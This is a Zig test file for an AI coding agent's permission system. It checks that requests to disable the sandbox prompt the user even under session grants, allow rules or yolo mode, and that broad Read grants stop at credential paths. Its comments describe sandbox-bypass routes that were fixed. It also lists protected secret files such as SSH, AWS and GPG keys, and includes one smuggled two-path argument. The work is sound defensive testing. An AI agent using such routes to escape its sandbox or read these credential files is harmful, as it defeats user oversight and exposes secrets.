    allocator.free(cfg.sandbox);
    // The whole point: a session that IS sandboxed, so promoting this one
    // call to danger-full-access is an observable change.
    cfg.sandbox = try allocator.dupe(u8, "workspace-write");

    var policy = try policy_mod.Policy.init(allocator);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(allocator, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(allocator);
    defer session_tools.deinit();
    if (case.bypass == .session_grant) {
        // Exactly what answering "always allow for this session" stores: the
        // BARE tool name, with no argument discrimination at all.
        try session_tools.put("Bash", {});
    }

    var rules = permission_rules_mod.Store.init(allocator);
    defer rules.deinit();
    if (case.bypass == .rule_allow) {
        try rules.addRule(.allow, .global, "Bash", "", "test", 0, "user");
    }

    const ctx = ToolExecContext{
        .allocator = allocator,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = case.interactive,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = case.yolo,
        .approval_handler = if (case.approver) |a| a.handler() else null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = if (case.bypass == .rule_allow) &rules else null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    return executeToolCall(ctx, "Bash", case.args);
}

/// The note `runApprovedToolTrace` appends when the override was dropped.
const override_dropped_note = "dangerouslyDisableSandbox ignored";

test "a session grant does not hand dangerouslyDisableSandbox an unsandboxed shell" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    // The reported repro: the user once answered "always allow for this
    // session" to ANY Bash prompt, so `session_approved_tools` holds the bare
    // name "Bash". executeToolCall then short-circuits to
    // runApprovedToolTrace without ever reading the risk tier -- so the HIGH
    // classification that was supposed to force a prompt never happens, and
    // the profile swap used to fire unseen.
    var trace = try runSandboxOverrideCase(alloc, &tmp, .{ .bypass = .session_grant, .interactive = false });
    defer trace.deinit(alloc);

    try testing.expectEqual(types.ApprovalState.session_approved, trace.approval_state);
    // Non-interactive: nobody can be asked, so the override is dropped and
    // the model is told. The command still ran, under workspace-write.
    try testing.expect(std.mem.indexOf(u8, trace.output, override_dropped_note) != null);
}

test "a permission-rule allow does not hand dangerouslyDisableSandbox an unsandboxed shell" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    // settings.json `permissions.allow: ["Bash"]` -- a blanket grant about
    // the TOOL, not about running it outside the sandbox.
    var trace = try runSandboxOverrideCase(alloc, &tmp, .{ .bypass = .rule_allow, .interactive = false });
    defer trace.deinit(alloc);

    try testing.expect(std.mem.indexOf(u8, trace.output, override_dropped_note) != null);
}

test "the sandbox-disable gate prompts above a blanket session grant" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    var approver = ScriptedApprover{ .response = .approve };
    var trace = try runSandboxOverrideCase(alloc, &tmp, .{
        .bypass = .session_grant,
        .interactive = true,
        .approver = &approver,
    });
    defer trace.deinit(alloc);

    // The prompt happened despite the session grant, and it said what was
    // actually being authorized.
    try testing.expectEqual(@as(usize, 1), approver.asked);
    try testing.expect(approver.sawMessage("sandbox DISABLED"));
    // Approved for this one call, so the override took effect: no note.
    try testing.expect(std.mem.indexOf(u8, trace.output, override_dropped_note) == null);
}

test "declining the sandbox-disable prompt blocks the call" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    var approver = ScriptedApprover{ .response = .deny };
    var trace = try runSandboxOverrideCase(alloc, &tmp, .{
        .bypass = .rule_allow,
        .interactive = true,
        .approver = &approver,
    });
    defer trace.deinit(alloc);

    try testing.expectEqual(@as(usize, 1), approver.asked);
    try testing.expect(!trace.executed);
    try testing.expect(std.mem.indexOf(u8, trace.output, "dangerouslyDisableSandbox denied") != null);
}

test "yolo mode does not bypass the sandbox-disable gate" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    var approver = ScriptedApprover{ .response = .approve };
    var trace = try runSandboxOverrideCase(alloc, &tmp, .{
        .bypass = .none,
        .interactive = true,
        .yolo = true,
        .approver = &approver,
    });
    defer trace.deinit(alloc);

    // yolo short-circuits approval.evaluate for the ordinary tier decision,
    // which is exactly why this gate passes yolo_mode=false explicitly.
    try testing.expectEqual(@as(usize, 1), approver.asked);
    try testing.expect(approver.sawMessage("sandbox DISABLED"));
}

test "a plain Bash call without the flag is never asked about the sandbox" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    // Do not over-gate: with no flag there is nothing to authorize, and a
    // session grant must still mean "just run it".
    var approver = ScriptedApprover{ .response = .approve };
    var trace = try runSandboxOverrideCase(alloc, &tmp, .{
        .bypass = .session_grant,
        .interactive = true,
        .approver = &approver,
        .args = "command=echo hi",
    });
    defer trace.deinit(alloc);

    try testing.expectEqual(@as(usize, 0), approver.asked);
    try testing.expect(std.mem.indexOf(u8, trace.output, override_dropped_note) == null);
}

/// An `AgentSpec` with the given `tools:`/`disallowedTools:` lists, allocated
/// from `testing.allocator`. Caller `deinit`s it. See the `admitAgentTools`
/// tests below.
fn zeroToolsTestAgent(
    tools: []const []const u8,
    disallowed: []const []const u8,
) !agents_mod.AgentSpec {
    const list = try testing.allocator.alloc([]u8, tools.len);
    for (tools, 0..) |name, i| list[i] = try testing.allocator.dupe(u8, name);
    const deny = try testing.allocator.alloc([]u8, disallowed.len);
    for (disallowed, 0..) |name, i| deny[i] = try testing.allocator.dupe(u8, name);
    return agents_mod.AgentSpec{
        .name = try testing.allocator.dupe(u8, "bench-zerotools"),
        .description = try testing.allocator.dupe(u8, ""),
        .system_prompt = try testing.allocator.dupe(u8, "p"),
        .model = try testing.allocator.dupe(u8, ""),
        .mode = .execution,
        .tools = list,
        .scope = .workspace,
        .source_path = try testing.allocator.dupe(u8, "x"),
        .mcp_servers = &.{},
        .disallowed_tools = deny,
        .skills = &.{},
        .effort = try testing.allocator.dupe(u8, ""),
        .permission_mode = try testing.allocator.dupe(u8, ""),
        .max_turns = null,
        .memory = try testing.allocator.dupe(u8, ""),
        .hooks_json = try testing.allocator.dupe(u8, ""),
        .color = try testing.allocator.dupe(u8, ""),
    };
}

/// The zero-tools verdict for one declared pair of lists: null when the spawn
/// is admitted, the refusal text (caller-owned) when it is refused. No MCP
/// client and no browser bridge, i.e. a session whose only tools are the
/// builtins.
fn zeroToolsVerdict(tools: []const []const u8, disallowed: []const []const u8) !?[]u8 {
    var agent = try zeroToolsTestAgent(tools, disallowed);
    defer agent.deinit(testing.allocator);
    return zeroToolsRefusal(testing.allocator, &agent, null, null);
}

test "bench-r15: an agent whose tools list resolves to nothing is refused" {
    // "Every entry in the subagent's tools list failed to match a usable
    // tool, so Claude Code refused to launch the subagent" -- the
    // documented example is the typo `Grpe` for `Grep`. Before this, the
    // list simply filtered every schema away and the subagent launched with
    // an empty tool set.
    const msg = (try zeroToolsVerdict(&.{"Grpe"}, &.{})) orelse
        return error.TestExpectedRefusal;
    defer testing.allocator.free(msg);
    try testing.expect(std.mem.indexOf(u8, msg, "zero tools") != null);
    try testing.expect(std.mem.indexOf(u8, msg, "bench-zerotools") != null);
    // Grouped by what went wrong: a typo is "Unrecognized".
    try testing.expect(std.mem.indexOf(u8, msg, "unrecognized [Grpe]") != null);
}

test "bench-r15: the zero-tools gate keys off the DECLARED list, not the effective one" {
    // The documented boundary, and the whole reason the gate is written as
    // "declared a non-empty list AND nothing in it resolved":
    // "Omitting the tools field never triggers this refusal. If you leave
    // the tools list empty, or disallowedTools removes every entry in it,
    // Claude Code also skips the refusal and launches the subagent without
    // tools."
    {
        // Field omitted / list empty -- the same shape either way.
        const none = try zeroToolsVerdict(&.{}, &.{});
        try testing.expect(none == null);
    }
    {
        // Every entry subtracted by disallowedTools: the list still
        // RESOLVED, so this launches with no tools rather than refusing.
        const none = try zeroToolsVerdict(&.{ "Read", "Grep" }, &.{ "Read", "Grep" });
        try testing.expect(none == null);
    }
    {
        // A list of nothing but whitespace is an empty list by another
        // spelling, not a list of unrecognized names.
        const none = try zeroToolsVerdict(&.{ "", "   " }, &.{});
        try testing.expect(none == null);
    }
}

test "bench-r15: one entry that resolves is enough to admit the spawn" {
    // The healthy arm `agent-tools-allowlist-narrows-nested` pins, plus the
    // mixed list: a typo next to a real tool narrows the set, it does not
    // refuse the agent.
    {
        const none = try zeroToolsVerdict(&.{ "Read", "Grep" }, &.{});
        try testing.expect(none == null);
    }
    {
        const none = try zeroToolsVerdict(&.{ "Grpe", "Grep" }, &.{});
        try testing.expect(none == null);
    }
    {
        // `*`/`all` is "every tool", which resolves by definition.
        const star = try zeroToolsVerdict(&.{"*"}, &.{});
        try testing.expect(star == null);
        const all = try zeroToolsVerdict(&.{"all"}, &.{});
        try testing.expect(all == null);
    }
    {
        // Case does not distinguish a tool name here any more than it does
        // in `agents.allowsTool`.
        const none = try zeroToolsVerdict(&.{"read"}, &.{});
        try testing.expect(none == null);
    }
}

test "bench-r15: a tool the session defers or leaves out of the default set still resolves" {
    // Measured against the STATIC builtin list, not this round's advertised
    // set: `Grep` is out of the documented default tool set on macOS/Linux
    // and `MultiEdit` is deferred behind ToolSearch, yet both are real tool
    // names dispatch accepts -- so `tools: Grep` must not be read as a typo.
    for ([_][]const u8{ "Grep", "Glob", "MultiEdit", "GitLog" }) |name| {
        const none = try zeroToolsVerdict(&.{name}, &.{});
        if (none) |msg| {
            defer testing.allocator.free(msg);
            std.debug.print("unexpected refusal for '{s}': {s}\n", .{ name, msg });
            return error.TestUnexpectedRefusal;
        }
    }
}

test "bench-r15: an MCP pattern that matches nothing in this session is its own group" {
    // "Matched no tools in this session: the entry is valid but no tool in
    // the current session matches it right now, such as mcp__github__* with
    // no GitHub MCP server connected." This session has no MCP client at
    // all, so that is exactly the state under test.
    const msg = (try zeroToolsVerdict(&.{"mcp__github__*"}, &.{})) orelse
        return error.TestExpectedRefusal;
    defer testing.allocator.free(msg);
    try testing.expect(std.mem.indexOf(u8, msg, "matched no tools in this session") != null);
    try testing.expect(std.mem.indexOf(u8, msg, "mcp__github__*") != null);
    // ...and it is NOT reported as a typo, which would send the user looking
    // for a misspelling in a perfectly well-formed entry.
    try testing.expect(std.mem.indexOf(u8, msg, "unrecognized") == null);
}

test "bench-r15: a wildcard entry over builtin names resolves" {
    // A name glob is matched as a glob, so an entry that covers real tools
    // is never refused -- the conservative side of `agents.allowsTool`,
    // which compares by exact name. See `admitAgentTools`.
    const none = try zeroToolsVerdict(&.{"Gre*"}, &.{});
    try testing.expect(none == null);
}

test "bench-r15: an entry with a call-shape specifier resolves to its tool" {
    // "Same format as `tools`", and an entry with a specifier "such as
    // `Bash(git push *)`, still removes the whole tool" -- so a specifier
    // names its tool here too, and must not read as a misspelling.
    for ([_][]const u8{ "Bash(git log:*)", "Bash(git push *)", "WebFetch(domain:*)" }) |entry| {
        const none = try zeroToolsVerdict(&.{entry}, &.{});
        if (none) |msg| {
            defer testing.allocator.free(msg);
            std.debug.print("unexpected refusal for '{s}': {s}\n", .{ entry, msg });
            return error.TestUnexpectedRefusal;
        }
    }
    // A specifier on a name that is still nothing stays a refusal: the
    // stripping resolves the NAME, it does not excuse the entry.
    const msg = (try zeroToolsVerdict(&.{"Grpe(x:*)"}, &.{})) orelse
        return error.TestExpectedRefusal;
    testing.allocator.free(msg);
}

test "bench-r15: the gate reads an agent FILE's tools list, in every YAML spelling" {
    // The gate is only as good as the entries the frontmatter parser hands
    // it, and nothing above exercises that path: these specs are built
    // in-memory with already-clean names. `tools` is documented as "a
    // comma-separated string such as `Read, Grep, Bash` or a YAML list", so
    // an agent FILE written either way has to be admitted -- a parse that
    // yields `[Read` / `Grep]` turns a legitimate definition into an agent
    // that can never be launched, and names the author's own `Read` as the
    // misspelling.
    const cases = [_][]const u8{
        "tools: Read, Grep\n",
        "tools: [Read, Grep]\n",
        "tools: [\"Read\", \"Grep\"]\n",
        "tools:\n  - Read\n  - Grep\n",
        // The comma-separated form is a plain YAML string, so it may be
        // written as a quoted one.
        "tools: \"Read, Grep\"\n",
    };
    const rt = @import("zcode_runtime");
    for (cases) |tools_line| {
        var tmp = testing.tmpDir(.{});
        defer tmp.cleanup();
        try tmp.dir.createDirPath(rt.io, ".claude/agents");
        const body = try std.fmt.allocPrint(
            testing.allocator,
            "---\nname: bench-r15-flow\ndescription: d\n{s}---\nBody.\n",
            .{tools_line},
        );
        defer testing.allocator.free(body);
        try tmp.dir.writeFile(rt.io, .{
            .sub_path = ".claude/agents/bench-r15-flow.md",
            .data = body,
        });

        const cwd = try @import("core/test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
        defer testing.allocator.free(cwd);

        var agent = (try agents_mod.findByName(testing.allocator, cwd, "bench-r15-flow")) orelse
            return error.TestAgentNotFound;
        defer agent.deinit(testing.allocator);

        try testing.expectEqual(@as(usize, 2), agent.tools.len);
        if (try zeroToolsRefusal(testing.allocator, &agent, null, null)) |msg| {
            defer testing.allocator.free(msg);
            std.debug.print("unexpected refusal for '{s}': {s}\n", .{ tools_line, msg });
            return error.TestUnexpectedRefusal;
        }
    }
}

test "bench-r15: an MCP server configured but not yet connected resolves its entries" {
    // zcode connects MCP servers lazily, so on a cold session a server from
    // `.mcp.json` has no session and no cached `tools/list` and contributes
    // no names at all. Refusing the agent for that would be refusing it for
    // being early: the tool is reachable the moment the first call connects
    // the server. The reference has no such state -- it connects every
    // configured server at session start -- so the documented "no GitHub MCP
    // server connected" is a server that is not configured, which is the
    // line `agentMcpEntryAwaitsConfiguredServer` draws.
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try @import("core/test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(root);
    const registry_path = try std.fs.path.join(testing.allocator, &.{ root, "registry.json" });
    defer testing.allocator.free(registry_path);

    var client = try mcp_client.Client.init(testing.allocator, registry_path);
    defer client.deinit();
    // Configured, never connected: no session, no cached tool list.
    try client.add("github", "node gh.js");
    try client.add("reports__v2", "node reports.js");
    try testing.expect(!client.isConnected("github"));

    const admitted = [_][]const u8{
        // The documented wildcard spelling, and the one the error text's own
        // advice tells the user to write.
        "mcp__github__*",
        // A named tool on it: unknowable until the server is listed.
        "mcp__github__create_issue",
        // "For that server, write `mcp__reports__v2__*`" -- a server name
        // that itself contains `__`, so the server cannot be read off as the
        // segment before the first `__`.
        "mcp__reports__v2__get_totals",
        "mcp__reports__v2__*",
    };
    for (admitted) |entry| {
        var agent = try zeroToolsTestAgent(&.{entry}, &.{});
        defer agent.deinit(testing.allocator);
        if (try zeroToolsRefusal(testing.allocator, &agent, &client, null)) |msg| {
            defer testing.allocator.free(msg);
            std.debug.print("unexpected refusal for '{s}': {s}\n", .{ entry, msg });
            return error.TestUnexpectedRefusal;
        }
    }

    // A server this session has never heard of is still the documented
    // "matched no tools in this session": fail-closed is not the question
    // here, but a gate that admits every `mcp__…` entry would report nothing
    // at all, and the user would never learn the server is missing.
    {
        var agent = try zeroToolsTestAgent(&.{"mcp__gitlab__*"}, &.{});
        defer agent.deinit(testing.allocator);
        const msg = (try zeroToolsRefusal(testing.allocator, &agent, &client, null)) orelse
            return error.TestExpectedRefusal;
        defer testing.allocator.free(msg);
        try testing.expect(std.mem.indexOf(u8, msg, "matched no tools in this session") != null);
        try testing.expect(std.mem.indexOf(u8, msg, "mcp__gitlab__*") != null);
    }
}

test "bench-r15: once a server's tools ARE known, a miss against them is still a miss" {
    // The admit-while-unknown arm above must not become "any mcp__ entry
    // passes". A server whose `tools/list` this session has seen contributes
    // its real names, so an entry that misses them misses for real and is
    // reported as documented.
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try @import("core/test_helpers.zig").tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(root);
    const registry_path = try std.fs.path.join(testing.allocator, &.{ root, "registry.json" });
    defer testing.allocator.free(registry_path);

    var client = try mcp_client.Client.init(testing.allocator, registry_path);
    defer client.deinit();
    try client.add("github", "node gh.js");
    const tools = try mcp_client.parseToolsResponse(testing.allocator,
        \\{"result":{"tools":[{"name":"create_issue","inputSchema":{"type":"object"}}]}}
    );
    defer mcp_client.freeToolInfos(testing.allocator, tools);
    client.cacheToolList("github", tools);

    {
        var agent = try zeroToolsTestAgent(&.{"mcp__github__create_issue"}, &.{});
        defer agent.deinit(testing.allocator);
        const none = try zeroToolsRefusal(testing.allocator, &agent, &client, null);
        try testing.expect(none == null);
    }
    {
        var agent = try zeroToolsTestAgent(&.{"mcp__github__create_isue"}, &.{});
        defer agent.deinit(testing.allocator);
        const msg = (try zeroToolsRefusal(testing.allocator, &agent, &client, null)) orelse
            return error.TestExpectedRefusal;
        defer testing.allocator.free(msg);
        try testing.expect(std.mem.indexOf(u8, msg, "matched no tools in this session") != null);
    }
}

test "bench-r21: a bare Read allow rule widens the containment boundary, and blockReads takes it back" {
    // Docs (permissions, "Allow a file tool outside the working
    // directories"): "To pre-approve paths outside them too, write the bare
    // name of each tool you want, such as `Edit` or `Read`." The read side
    // was left out, so `allow: ["Read"]` in user settings was pre-approval
    // that the containment refusal then overruled -- and with the read
    // always refused, a `/path` deny rule in user settings could never be
    // seen to anchor anywhere.
    const alloc = testing.allocator;
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    var ctx = testExecContext(alloc, cwd, &cfg, &policy, &audit, &session_tools, &rules);

    // The serialized kv blob the gate really hands this seam, not a JSON
    // one: `toolBounds` passes the same `args` string containment reads
    // through `sandbox.path_arg_keys`, so the two always see one path.
    const outside = "file_path=/elsewhere/notes.txt";

    // No rule yet: nothing is widened, on either side.
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Read", outside));
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Write", outside));

    try rules.addSettingsFileRuleString(.allow, .global, "Read", "settings.json", "user settings");
    try testing.expect(bareAllowRuleWidensTool(ctx, "Read", outside));
    // Per tool, as the docs write it ("the bare name of each tool you
    // want"): the bare `Read` does not hand the grant to Grep, Glob or the
    // write side.
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Grep", outside));
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Glob", outside));
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Write", outside));
    // Nor does a tool that takes no path argument at all.
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Bash", outside));

    // A NETWORK path is pre-approved by nothing, "including a rule for the
    // whole tool, such as `Read`", because looking one up contacts the host
    // it names.
    for ([_][]const u8{
        "file_path=/net/fileserver/notes.txt",
        "file_path=//fileserver/share/notes.txt",
        "path=/net/fileserver",
    }) |net_args| {
        try testing.expect(!bareAllowRuleWidensTool(ctx, "Read", net_args));
    }
    // A path that merely starts with the same letters is not one.
    try testing.expect(bareAllowRuleWidensTool(ctx, "Read", "file_path=/network/notes.txt"));

    // The read side's take-back key is the READ one. A session that blocked
    // outside writes did not thereby block outside reads.
    ctx.block_writes_outside_working_dirs = true;
    try testing.expect(bareAllowRuleWidensTool(ctx, "Read", outside));
    ctx.block_writes_outside_working_dirs = false;
    ctx.block_reads_outside_working_dirs = true;
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Read", outside));

    // And the write side still answers to its own key only.
    try rules.addSettingsFileRuleString(.allow, .global, "Write", "settings.json", "user settings");
    try testing.expect(bareAllowRuleWidensTool(ctx, "Write", outside));
    ctx.block_writes_outside_working_dirs = true;
    try testing.expect(!bareAllowRuleWidensTool(ctx, "Write", outside));
}

test "bench-r21 fixup: the bare read grant stops at a protected path" {
    // Workspace containment was the ONLY gate between an auto-approved read
    // and credential material: the bypass-immune path-safety floor is
    // write-only, both at the agent gate (`approval.isPathSafetyTool` is the
    // edit tools plus Delete/Move/Copy) and in the tool layer
    // (`tools/file.zig` runs `pathSafetyRefusal` from `write`/`edit`/
    // `multiEdit` only). Handing the outside-the-working-directories grant to
    // the read tools without replacing that gate turned `allow: ["Read"]`
    // into unprompted read access to `~/.ssh/id_rsa` anywhere on the
    // filesystem, in every permission mode. So the grant stops at a protected
    // path, and containment refuses the call exactly as it did before.
    const alloc = testing.allocator;
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try @import("core/test_helpers.zig").tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    const ctx = testExecContext(alloc, cwd, &cfg, &policy, &audit, &session_tools, &rules);

    try rules.addSettingsFileRuleString(.allow, .global, "Read", "settings.json", "user settings");
    try rules.addSettingsFileRuleString(.allow, .global, "Grep", "settings.json", "user settings");
    try rules.addSettingsFileRuleString(.allow, .global, "Glob", "settings.json", "user settings");

    // An ordinary file outside the working directories IS pre-approved --
    // that is the documented grant, and it stays.
    try testing.expect(bareAllowRuleWidensTool(ctx, "Read", "file_path=/elsewhere/notes.txt"));
    try testing.expect(bareAllowRuleWidensTool(ctx, "Grep", "path=/elsewhere/docs"));

    // Credential material is not, on any read-side tool: the credential
    // directories, a key or `.netrc` by name wherever it sits, a shell
    // startup file, and zcode's own config (which is the policy that is
    // supposed to be constraining the session).
    for ([_][]const u8{
        "file_path=/home/u/.ssh/id_rsa",
        "file_path=~/.aws/credentials",
        "file_path=/home/u/.gnupg/secring.gpg",
        "file_path=/home/u/.kube/config",
        "file_path=/elsewhere/copied/id_ed25519",
        "file_path=/home/u/.netrc",
        "file_path=/home/u/.bashrc",
        "path=/home/u/.ssh",
        "path=/home/u/.config/zcode",
    }) |protected| {
        try testing.expect(!bareAllowRuleWidensTool(ctx, "Read", protected));
        try testing.expect(!bareAllowRuleWidensTool(ctx, "Grep", protected));
        try testing.expect(!bareAllowRuleWidensTool(ctx, "Glob", protected));
    }

    // The hidden end of a two-ended call counts too: the floor reads every
    // `sandbox.path_arg_keys` spelling, not just the first one.
    try testing.expect(!bareAllowRuleWidensTool(
        ctx,
        "Read",
        "path=/elsewhere/notes.txt;exit_path=/home/u/.ssh/id_rsa",
    ));

    // The EDIT side is deliberately unchanged. `pathSafetyGate` prompts for
    // the same path ABOVE this boundary, so re-deciding it here would turn an
    // answered prompt into a refusal.
    try rules.addSettingsFileRuleString(.allow, .global, "Write", "settings.json", "user settings");
    const authorized_keys = "file_path=/home/u/.ssh/authorized_keys";
    try testing.expect(approval_mod.pathSafetyVerdict("Write", authorized_keys) != null);
    try testing.expect(bareAllowRuleWidensTool(ctx, "Write", authorized_keys));
    // And the read side has no such prompt to lean on -- which is the whole
    // reason the exclusion above has to exist.
    try testing.expect(approval_mod.pathSafetyVerdict("Read", "file_path=/home/u/.ssh/id_rsa") == null);
}
